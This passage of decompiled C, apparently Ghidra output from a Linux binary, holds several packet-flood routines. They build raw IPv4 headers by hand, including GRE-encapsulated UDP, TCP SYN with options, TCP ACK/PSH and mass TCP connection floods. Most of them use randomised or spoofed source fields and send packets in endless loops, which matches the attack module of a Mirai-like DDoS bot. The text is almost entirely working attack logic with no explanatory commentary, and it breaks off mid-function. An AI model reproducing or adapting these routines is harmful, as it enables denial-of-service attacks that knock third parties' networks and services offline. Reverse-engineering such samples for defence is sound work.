        for (local_160[0] = 0; local_160[0] < (int)(uint)param_1; local_160[0] = local_160[0] + 1) {
          lVar25 = *(long *)(lVar22 + (long)local_160[0] * 8);
          if (sVar11 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar25 + 4) = uVar13;
          }
          if (cVar10 != '\0') {
            FUN_00405673(lVar25 + 0x28,iVar15);
          }
          *(undefined2 *)(lVar25 + 10) = 0;
          uVar13 = FUN_00401bec(lVar25,0x14);
          *(undefined2 *)(lVar25 + 10) = uVar13;
          lVar27 = (long)local_160[0] * 0x10 + lVar21;
          uVar18 = *(uint *)(lVar27 + 4);
          *(uint *)(lVar27 + 4) = uVar18 + 1;
          uVar14 = FUN_00408d60(uVar18 & 0xffff);
          *(uint *)(lVar25 + 0x18) = (uint)uVar14;
          uVar14 = FUN_00408d60(*(undefined2 *)(lVar21 + 8 + (long)local_160[0] * 0x10));
          *(undefined2 *)(lVar25 + 0x24) = 0;
          *(uint *)(lVar25 + 0x1c) = (uint)uVar14;
          uVar13 = FUN_00408d60((short)iVar15 + 0x14);
          uVar13 = FUN_00401c35(lVar25,lVar25 + 0x14,uVar13,iVar15 + 0x14);
          *(undefined2 *)(lVar25 + 0x24) = uVar13;
          lVar27 = (long)local_160[0] * 0x18 + param_2;
          *(undefined2 *)(lVar27 + 2) = *(undefined2 *)(lVar25 + 0x16);
          FUN_00408fb0(iVar16,lVar25,(long)iVar15 + 0x28,0x4000,lVar27,0x10);
        }
      } while( true );
    }
    while( true ) {
      iVar17 = FUN_00409020(2,1,0);
      if (iVar17 == -1) break;
      uVar18 = FUN_00406a30(iVar17,3,0);
      FUN_00406a30(iVar17,4,uVar18 | 0x800);
      local_158 = 2;
      lVar25 = (long)local_160[0] * 0x18 + param_2;
      iVar19 = *(int *)(lVar25 + 0x10);
      if (*(byte *)(lVar25 + 0x14) < 0x20) {
        iVar19 = FUN_00408f30();
        uVar18 = FUN_004055fd();
        iVar19 = FUN_00408d50((uVar18 >>
                              (*(byte *)(param_2 + 0x14 + (long)local_160[0] * 0x18) & 0x1f)) +
                              iVar19);
      }
      local_154 = iVar19;
      if (sVar12 == -1) {
        local_156 = FUN_004055fd();
      }
      else {
        local_156 = FUN_00408d60(sVar12);
      }
      FUN_00408cb0(iVar17,&local_158,0x10);
      lVar25 = FUN_00409d50(0);
      do {
        local_160[1] = 0x10;
        uVar18 = FUN_00408f60(iVar16,local_138,0x100,0x4000,local_148,local_160 + 1);
        if (uVar18 == 0xffffffff) {
          return;
        }
        if (((local_144 == local_154) && (0x28 < uVar18)) && (local_124 == local_156)) {
          if ((~local_117 & 0x12) == 0) {
            uVar20 = *(undefined4 *)(unaff_R12 + 4);
            piVar26 = (int *)((long)local_160[0] * 0x10 + lVar21);
            *piVar26 = local_154;
            iVar17 = FUN_00408f30(uVar20);
            uVar20 = *(undefined4 *)(unaff_R12 + 8);
            piVar26[1] = iVar17;
            lVar25 = (long)local_160[0];
            uVar20 = FUN_00408f30(uVar20);
            uVar13 = *(undefined2 *)(unaff_R12 + 2);
            *(undefined4 *)(lVar25 * 0x10 + lVar21 + 8) = uVar20;
            lVar27 = (long)local_160[0];
            lVar25 = lVar27 * 0x10 + lVar21;
            *(undefined2 *)(lVar25 + 0xc) = uVar13;
            *(short *)(lVar25 + 0xe) = local_156;
            puVar23 = (undefined1 *)thunk_FUN_004083d0((long)iVar15 + 0x28);
            *puVar23 = 0x45;
            unaff_R12 = puVar23 + 0x14;
            *(undefined1 **)(lVar22 + lVar27 * 8) = puVar23;
            puVar23[1] = uVar1;
            uVar13 = FUN_00408d60((short)iVar15 + 0x28);
            *(undefined2 *)(puVar23 + 2) = uVar13;
            uVar13 = FUN_00408d60(sVar11);
            puVar23[8] = uVar2;
            *(undefined2 *)(puVar23 + 4) = uVar13;
            if (cVar3 != '\0') {
              uVar13 = FUN_00408d60(0x4000);
              *(undefined2 *)(puVar23 + 6) = uVar13;
            }
            uVar20 = DAT_0040e740;
            puVar23[9] = 6;
            *(undefined4 *)(puVar23 + 0xc) = uVar20;
            puVar24 = (undefined4 *)((long)local_160[0] * 0x10 + lVar21);
            *(undefined4 *)(puVar23 + 0x10) = *puVar24;
            *(undefined4 *)(puVar23 + 0x14) = puVar24[3];
            uVar20 = puVar24[1];
            *(undefined4 *)(puVar23 + 0x18) = puVar24[2];
            *(undefined4 *)(puVar23 + 0x1c) = uVar20;
            *(ushort *)(puVar23 + 0x20) = (ushort)*(undefined4 *)(puVar23 + 0x20) & 0xee0f | 0x1180;
            uVar13 = FUN_004055fd();
            *(undefined2 *)(puVar23 + 0x22) = uVar13;
            puVar23[0x21] =
                 (bVar8 & 1) * '\x02' | bVar9 & 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                 (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar23[0x21] & 0xc0;
            FUN_00405673(puVar23 + 0x28,iVar15);
            goto LAB_00402314;
          }
          if ((local_117 & 5) != 0) break;
        }
        lVar27 = FUN_00409d50(0);
      } while (lVar27 - lVar25 < 0xb);
      FUN_00409db0(iVar17);
    }
LAB_00402314:
    local_160[0] = local_160[0] + 1;
  } while( true );
}

// ---- FUN_0040243d @ 0040243d ----

void FUN_0040243d(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  short sVar7;
  short sVar8;
  undefined2 uVar9;
  short sVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  uint uVar15;
  undefined4 uVar16;
  long lVar17;
  undefined1 *puVar18;
  long lVar19;
  undefined4 *puVar20;
  long lVar21;
  int local_3c [3];
  
  lVar17 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  uVar6 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,1);
  sVar7 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar8 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar11 = FUN_004019cd(param_3,param_4,0,0x200);
  cVar4 = FUN_004019cd(param_3,param_4,1,1);
  cVar5 = FUN_004019cd(param_3,param_4,0x13,0);
  iVar12 = FUN_004019cd(param_3,param_4,0x19,DAT_0040e740);
  iVar13 = FUN_00409020(2,3,6);
  if (iVar13 != -1) {
    local_3c[0] = 1;
    iVar14 = FUN_00408ff0(iVar13,0,3,local_3c,4);
    if (iVar14 != -1) {
      for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
        lVar21 = (long)local_3c[0];
        puVar18 = (undefined1 *)FUN_00406d80(0x5e6,8);
        *puVar18 = 0x45;
        *(undefined1 **)(lVar17 + lVar21 * 8) = puVar18;
        puVar18[1] = uVar1;
        sVar10 = (short)iVar11;
        uVar9 = FUN_00408d60(sVar10 + 0x34);
        *(undefined2 *)(puVar18 + 2) = uVar9;
        uVar9 = FUN_00408d60(uVar6);
        puVar18[8] = uVar2;
        *(undefined2 *)(puVar18 + 4) = uVar9;
        if (cVar3 != '\0') {
          uVar9 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar18 + 6) = uVar9;
        }
        puVar18[9] = 0x2f;
        *(int *)(puVar18 + 0xc) = iVar12;
        *(undefined4 *)(puVar18 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_3c[0] * 0x18)
        ;
        uVar9 = FUN_00408d60(0x800);
        puVar18[0x18] = 0x45;
        *(undefined2 *)(puVar18 + 0x16) = uVar9;
        puVar18[0x19] = uVar1;
        uVar9 = FUN_00408d60(sVar10 + 0x1c);
        *(undefined2 *)(puVar18 + 0x1a) = uVar9;
        uVar9 = FUN_00408d60(~uVar6);
        puVar18[0x20] = uVar2;
        *(undefined2 *)(puVar18 + 0x1c) = uVar9;
        if (cVar3 != '\0') {
          uVar9 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar18 + 0x1e) = uVar9;
        }
        puVar18[0x21] = 0x11;
        iVar14 = FUN_004055fd();
        *(int *)(puVar18 + 0x24) = iVar14;
        if (cVar5 == '\0') {
          iVar14 = 0x3ff - iVar14;
        }
        else {
          iVar14 = *(int *)(puVar18 + 0x10);
        }
        *(int *)(puVar18 + 0x28) = iVar14;
        uVar9 = FUN_00408d60(sVar7);
        *(undefined2 *)(puVar18 + 0x2c) = uVar9;
        uVar9 = FUN_00408d60(sVar8);
        *(undefined2 *)(puVar18 + 0x2e) = uVar9;
        uVar9 = FUN_00408d60(sVar10 + 8);
        *(undefined2 *)(puVar18 + 0x30) = uVar9;
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          lVar21 = *(long *)(lVar17 + (long)local_3c[0] * 8);
          lVar19 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar19 + 0x14) < 0x20) {
            iVar14 = FUN_00408f30(*(undefined4 *)(lVar19 + 0x10));
            uVar15 = FUN_004055fd();
            uVar16 = FUN_00408d50((uVar15 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                                  iVar14);
            *(undefined4 *)(lVar21 + 0x10) = uVar16;
          }
          if (iVar12 == -1) {
            uVar16 = FUN_004055fd();
            *(undefined4 *)(lVar21 + 0xc) = uVar16;
          }
          if (uVar6 == 0xffff) {
            sVar10 = FUN_004055fd();
            *(short *)(lVar21 + 4) = sVar10;
            *(short *)(lVar21 + 0x1c) = 999 - sVar10;
          }
          if (sVar7 == -1) {
            uVar9 = FUN_004055fd();
            *(undefined2 *)(lVar21 + 0x2c) = uVar9;
          }
          if (sVar8 == -1) {
            uVar9 = FUN_004055fd();
            *(undefined2 *)(lVar21 + 0x2e) = uVar9;
          }
          if (cVar5 == '\0') {
            uVar16 = FUN_004055fd();
          }
          else {
            uVar16 = *(undefined4 *)(lVar21 + 0x10);
          }
          *(undefined4 *)(lVar21 + 0x28) = uVar16;
          if (cVar4 != '\0') {
            FUN_00405673(lVar21 + 0x34,iVar11);
          }
          *(undefined2 *)(lVar21 + 10) = 0;
          uVar9 = FUN_00401bec(lVar21,0x14);
          *(undefined2 *)(lVar21 + 0x22) = 0;
          *(undefined2 *)(lVar21 + 10) = uVar9;
          uVar9 = FUN_00401bec(lVar21 + 0x18,0x14);
          *(undefined2 *)(lVar21 + 0x32) = 0;
          *(undefined2 *)(lVar21 + 0x22) = uVar9;
          uVar9 = FUN_00401c35(lVar21 + 0x18,lVar21 + 0x2c,*(undefined2 *)(lVar21 + 0x30),iVar11 + 8
                              );
          *(undefined2 *)(lVar21 + 0x32) = uVar9;
          puVar20 = (undefined4 *)((long)local_3c[0] * 0x18 + param_2);
          puVar20[1] = *(undefined4 *)(lVar21 + 0x10);
          *puVar20 = 2;
          FUN_00408fb0(iVar13,lVar21,(long)iVar11 + 0x34,0x4000,puVar20,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar13);
  }
  return;
}

// ---- FUN_004028af @ 004028af ----

void FUN_004028af(undefined8 param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined2 uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  int *piVar7;
  int *piVar8;
  long lVar9;
  ulong uVar10;
  undefined1 *puVar11;
  long *plVar12;
  byte bVar13;
  int local_2fc0 [6];
  undefined2 local_2fa8;
  undefined2 local_2fa6;
  undefined4 local_2fa4;
  long local_2f98 [16];
  int local_2f18 [3000];
  int local_38 [2];
  
  bVar13 = 0;
  uVar2 = FUN_004019cd(param_3,param_4,0,0x200);
  uVar1 = FUN_004019cd(param_3,param_4,7,0xffff);
  uVar10 = (ulong)(ushort)uVar2;
  puVar6 = (undefined1 *)thunk_FUN_004083d0(uVar10);
  local_2fa8 = 2;
  local_2fa6 = FUN_00408d60(uVar1);
  local_2fa4 = *(undefined4 *)(param_2 + 0x10);
  puVar11 = puVar6;
  for (; piVar7 = local_2f18, uVar10 != 0; uVar10 = uVar10 - 1) {
    *puVar11 = 0;
    puVar11 = puVar11 + (ulong)bVar13 * -2 + 1;
  }
  do {
    *piVar7 = -1;
    piVar8 = piVar7 + 3;
    piVar7[1] = 0;
    piVar7[2] = 0;
    piVar7 = piVar8;
  } while (piVar8 != local_38);
  do {
    local_2fc0[1] = 4;
    local_2fc0[0] = 0;
    piVar7 = local_2f18;
    do {
      iVar3 = piVar7[1];
      if (iVar3 == 1) {
        local_2fc0[2] = 0;
        local_2fc0[3] = 0;
        plVar12 = local_2f98;
        for (lVar9 = 0x20; lVar9 != 0; lVar9 = lVar9 + -1) {
          *(undefined4 *)plVar12 = 0;
          plVar12 = (long *)((long)plVar12 + ((ulong)bVar13 * -2 + 1) * 4);
        }
        iVar3 = *piVar7;
        local_2fc0[4] = 10;
        local_2fc0[5] = 0;
        local_2f98[(ulong)(long)iVar3 >> 6] = 1L << ((byte)iVar3 & 0x3f);
        iVar5 = FUN_00409370(iVar3 + 1,0,local_2f98);
        if (iVar5 == 1) {
          FUN_00408d20(iVar3,1,4,local_2fc0);
          if (local_2fc0[0] == 0) {
            piVar7[1] = 2;
          }
          else {
LAB_00402b15:
            FUN_00409db0(iVar3);
            piVar7[1] = 0;
LAB_00402b21:
            piVar7[2] = 0;
          }
        }
        else {
          if (iVar5 == -1) {
            FUN_00409db0(iVar3);
            piVar7[1] = 0;
            piVar7[2] = 0;
          }
          iVar5 = piVar7[2];
          lVar9 = FUN_00409d50(0);
          if ((long)(ulong)(iVar5 + 5) < lVar9) goto LAB_00402b15;
        }
      }
      else if (iVar3 == 2) {
        if ((short)uVar2 == 1) {
          iVar3 = FUN_004090e0();
          uVar2 = iVar3 % 400 + 500;
        }
        FUN_00405673(puVar6,uVar2 & 0xffff);
        iVar3 = *piVar7;
        lVar9 = FUN_00408fa0(iVar3,puVar6,uVar2 & 0xffff,0x4000);
        if ((lVar9 == -1) && (piVar8 = (int *)FUN_004069c0(), *piVar8 != 0xb)) goto LAB_00402b15;
      }
      else if (iVar3 == 0) {
        iVar3 = FUN_00409020(2,1,0);
        *piVar7 = iVar3;
        if (iVar3 != -1) {
          uVar4 = FUN_00406a30(iVar3,3,0);
          FUN_00406a30(iVar3,4,uVar4 | 0x800);
          piVar8 = (int *)FUN_004069c0();
          *piVar8 = 0;
          iVar5 = FUN_00408cb0(iVar3,&local_2fa8,0x10);
          if ((iVar5 != -1) || (*piVar8 != 0x73)) {
            FUN_00409db0(iVar3);
            goto LAB_00402b21;
          }
          piVar7[1] = 1;
          iVar3 = FUN_00409d50(0);
          piVar7[2] = iVar3;
        }
      }
      piVar7 = piVar7 + 3;
    } while (piVar7 != local_38);
  } while( true );
}

// ---- FUN_00402b38 @ 00402b38 ----

void FUN_00402b38(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  ushort uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  uint uVar20;
  undefined4 uVar21;
  long lVar22;
  undefined1 *puVar23;
  long lVar24;
  long lVar25;
  undefined2 local_78;
  char local_74;
  int local_3c [3];
  
  lVar22 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar4 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,1);
  sVar5 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar6 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar15 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x12,0);
  uVar7 = FUN_004019cd(param_3,param_4,0xb,0);
  uVar8 = FUN_004019cd(param_3,param_4,0xc,0);
  uVar9 = FUN_004019cd(param_3,param_4,0xd,0);
  uVar10 = FUN_004019cd(param_3,param_4,0xe,0);
  uVar11 = FUN_004019cd(param_3,param_4,0xf,1);
  uVar12 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar17 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar18 = FUN_00409020(2,3,6);
  if (iVar18 != -1) {
    local_3c[0] = 1;
    iVar19 = FUN_00408ff0(iVar18,0,3,local_3c,4);
    if (iVar19 != -1) {
      for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
        lVar25 = (long)local_3c[0];
        puVar23 = (undefined1 *)FUN_00406d80(0x80,1);
        *puVar23 = 0x45;
        *(undefined1 **)(lVar22 + lVar25 * 8) = puVar23;
        puVar23[1] = uVar1;
        uVar13 = FUN_00408d60(0x3c);
        *(undefined2 *)(puVar23 + 2) = uVar13;
        uVar13 = FUN_00408d60(sVar4);
        puVar23[8] = uVar2;
        *(undefined2 *)(puVar23 + 4) = uVar13;
        if (cVar3 != '\0') {
          uVar13 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar23 + 6) = uVar13;
        }
        puVar23[9] = 6;
        *(int *)(puVar23 + 0xc) = iVar17;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_3c[0] * 0x18)
        ;
        uVar13 = FUN_00408d60(sVar5);
        *(undefined2 *)(puVar23 + 0x14) = uVar13;
        uVar13 = FUN_00408d60(sVar6);
        local_78 = (undefined2)iVar15;
        *(undefined2 *)(puVar23 + 0x16) = uVar13;
        uVar14 = FUN_00408d60(local_78);
        *(undefined2 *)(puVar23 + 0x28) = 0x402;
        *(uint *)(puVar23 + 0x18) = (uint)uVar14;
        *(ushort *)(puVar23 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar23 + 0x20) & 0xc00f;
        uVar20 = FUN_004055fd();
        uVar13 = FUN_00408d60((uVar20 & 0xf) + 0x578);
        *(undefined4 *)(puVar23 + 0x2c) = 0xa080204;
        *(undefined2 *)(puVar23 + 0x2a) = uVar13;
        uVar21 = FUN_004055fd();
        *(undefined4 *)(puVar23 + 0x30) = uVar21;
        *(undefined8 *)(puVar23 + 0x34) = 0x603030100000000;
      }
      local_74 = (char)uVar7;
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          lVar25 = *(long *)(lVar22 + (long)local_3c[0] * 8);
          lVar24 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar24 + 0x14) < 0x20) {
            iVar19 = FUN_00408f30(*(undefined4 *)(lVar24 + 0x10));
            uVar20 = FUN_004055fd();
            uVar21 = FUN_00408d50((uVar20 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                                  iVar19);
            *(undefined4 *)(lVar25 + 0x10) = uVar21;
          }
          if (iVar17 == -1) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar25 + 0xc) = uVar21;
          }
          if (sVar4 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar25 + 4) = uVar13;
          }
          if (sVar5 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar25 + 0x14) = uVar13;
          }
          if (sVar6 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar25 + 0x16) = uVar13;
          }
          if (iVar15 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar25 + 0x18) = uVar21;
          }
          if (iVar16 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar25 + 0x1c) = uVar21;
          }
          if (local_74 != '\0') {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar25 + 0x26) = uVar13;
          }
          *(undefined2 *)(lVar25 + 10) = 0;
          uVar13 = FUN_00401bec(lVar25,0x14);
          *(undefined2 *)(lVar25 + 0x24) = 0;
          *(undefined2 *)(lVar25 + 10) = uVar13;
          uVar13 = FUN_00408d60(0x28);
          uVar13 = FUN_00401c35(lVar25,lVar25 + 0x14,uVar13,0x28);
          *(undefined2 *)(lVar25 + 0x24) = uVar13;
          lVar24 = (long)local_3c[0] * 0x18 + param_2;
          *(undefined2 *)(lVar24 + 2) = *(undefined2 *)(lVar25 + 0x16);
          FUN_00408fb0(iVar18,lVar25,0x3c,0x4000,lVar24,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar18);
  }
  return;
}

// ---- FUN_00402fc6 @ 00402fc6 ----

void FUN_00402fc6(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  ushort uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  long lVar24;
  undefined1 *puVar25;
  long lVar26;
  long lVar27;
  undefined2 local_80;
  char local_7c;
  int local_3c [3];
  
  lVar24 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar5 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,0);
  sVar6 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar7 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_004019cd(param_3,param_4,0x12,0xffff);
  uVar8 = FUN_004019cd(param_3,param_4,0xb,0);
  uVar9 = FUN_004019cd(param_3,param_4,0xc,1);
  uVar10 = FUN_004019cd(param_3,param_4,0xd,0);
  uVar11 = FUN_004019cd(param_3,param_4,0xe,0);
  uVar12 = FUN_004019cd(param_3,param_4,0xf,0);
  uVar13 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar18 = FUN_004019cd(param_3,param_4,0,0x200);
  cVar4 = FUN_004019cd(param_3,param_4,1,1);
  iVar19 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar20 = FUN_00409020(2,3,6);
  if (iVar20 != -1) {
    local_3c[0] = 1;
    iVar21 = FUN_00408ff0(iVar20,0,3,local_3c,4);
    if (iVar21 != -1) {
      local_7c = (char)uVar10;
      for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
        lVar27 = (long)local_3c[0];
        puVar25 = (undefined1 *)FUN_00406d80(0x5e6,1);
        *puVar25 = 0x45;
        *(undefined1 **)(lVar24 + lVar27 * 8) = puVar25;
        puVar25[1] = uVar1;
        uVar14 = FUN_00408d60((short)iVar18 + 0x28);
        *(undefined2 *)(puVar25 + 2) = uVar14;
        uVar14 = FUN_00408d60(sVar5);
        puVar25[8] = uVar2;
        *(undefined2 *)(puVar25 + 4) = uVar14;
        if (cVar3 != '\0') {
          uVar14 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar25 + 6) = uVar14;
        }
        puVar25[9] = 6;
        *(int *)(puVar25 + 0xc) = iVar19;
        *(undefined4 *)(puVar25 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_3c[0] * 0x18)
        ;
        uVar14 = FUN_00408d60(sVar6);
        *(undefined2 *)(puVar25 + 0x14) = uVar14;
        uVar14 = FUN_00408d60(sVar7);
        local_80 = (undefined2)iVar16;
        *(undefined2 *)(puVar25 + 0x16) = uVar14;
        uVar15 = FUN_00408d60(local_80);
        *(uint *)(puVar25 + 0x18) = (uint)uVar15;
        *(ushort *)(puVar25 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar25 + 0x20) & 0xc00f;
        uVar14 = FUN_004055fd();
        *(undefined2 *)(puVar25 + 0x22) = uVar14;
        if (local_7c != '\0') {
          puVar25[0x21] = puVar25[0x21] | 8;
        }
        FUN_00405673(puVar25 + 0x28,iVar18);
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          lVar27 = *(long *)(lVar24 + (long)local_3c[0] * 8);
          lVar26 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar26 + 0x14) < 0x20) {
            iVar21 = FUN_00408f30(*(undefined4 *)(lVar26 + 0x10));
            uVar22 = FUN_004055fd();
            uVar23 = FUN_00408d50((uVar22 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                                  iVar21);
            *(undefined4 *)(lVar27 + 0x10) = uVar23;
          }
          if (iVar19 == -1) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0xc) = uVar23;
          }
          if (sVar5 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x16) = uVar14;
          }
          if (iVar16 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x18) = uVar23;
          }
          if (iVar17 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x1c) = uVar23;
          }
          if (cVar4 != '\0') {
            FUN_00405673(lVar27 + 0x28,iVar18);
          }
          *(undefined2 *)(lVar27 + 10) = 0;
          uVar14 = FUN_00401bec(lVar27,0x14);
          *(undefined2 *)(lVar27 + 0x24) = 0;
          *(undefined2 *)(lVar27 + 10) = uVar14;
          uVar14 = FUN_00408d60((short)iVar18 + 0x14);
          uVar14 = FUN_00401c35(lVar27,lVar27 + 0x14,uVar14,iVar18 + 0x14);
          *(undefined2 *)(lVar27 + 0x24) = uVar14;
          lVar26 = (long)local_3c[0] * 0x18 + param_2;
          *(undefined2 *)(lVar26 + 2) = *(undefined2 *)(lVar27 + 0x16);
          FUN_00408fb0(iVar20,lVar27,(long)iVar18 + 0x28,0x4000,lVar26,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar20);
  }
  return;
}

// ---- thunk_FUN_00402fc6 @ 004034bb ----

void thunk_FUN_00402fc6(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  ushort uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  long lVar24;
  undefined1 *puVar25;
  long lVar26;
  long lVar27;
  undefined2 uStack_80;
  char cStack_7c;
  int aiStack_3c [3];
  
  lVar24 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar5 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,0);
  sVar6 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar7 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_004019cd(param_3,param_4,0x12,0xffff);
  uVar8 = FUN_004019cd(param_3,param_4,0xb,0);
  uVar9 = FUN_004019cd(param_3,param_4,0xc,1);
  uVar10 = FUN_004019cd(param_3,param_4,0xd,0);
  uVar11 = FUN_004019cd(param_3,param_4,0xe,0);
  uVar12 = FUN_004019cd(param_3,param_4,0xf,0);
  uVar13 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar18 = FUN_004019cd(param_3,param_4,0,0x200);
  cVar4 = FUN_004019cd(param_3,param_4,1,1);
  iVar19 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar20 = FUN_00409020(2,3,6);
  if (iVar20 != -1) {
    aiStack_3c[0] = 1;
    iVar21 = FUN_00408ff0(iVar20,0,3,aiStack_3c,4);
    if (iVar21 != -1) {
      cStack_7c = (char)uVar10;
      for (aiStack_3c[0] = 0; aiStack_3c[0] < (int)(uint)param_1; aiStack_3c[0] = aiStack_3c[0] + 1)
      {
        lVar27 = (long)aiStack_3c[0];
        puVar25 = (undefined1 *)FUN_00406d80(0x5e6,1);
        *puVar25 = 0x45;
        *(undefined1 **)(lVar24 + lVar27 * 8) = puVar25;
        puVar25[1] = uVar1;
        uVar14 = FUN_00408d60((short)iVar18 + 0x28);
        *(undefined2 *)(puVar25 + 2) = uVar14;
        uVar14 = FUN_00408d60(sVar5);
        puVar25[8] = uVar2;
        *(undefined2 *)(puVar25 + 4) = uVar14;
        if (cVar3 != '\0') {
          uVar14 = FUN_00408d60(0x4000);
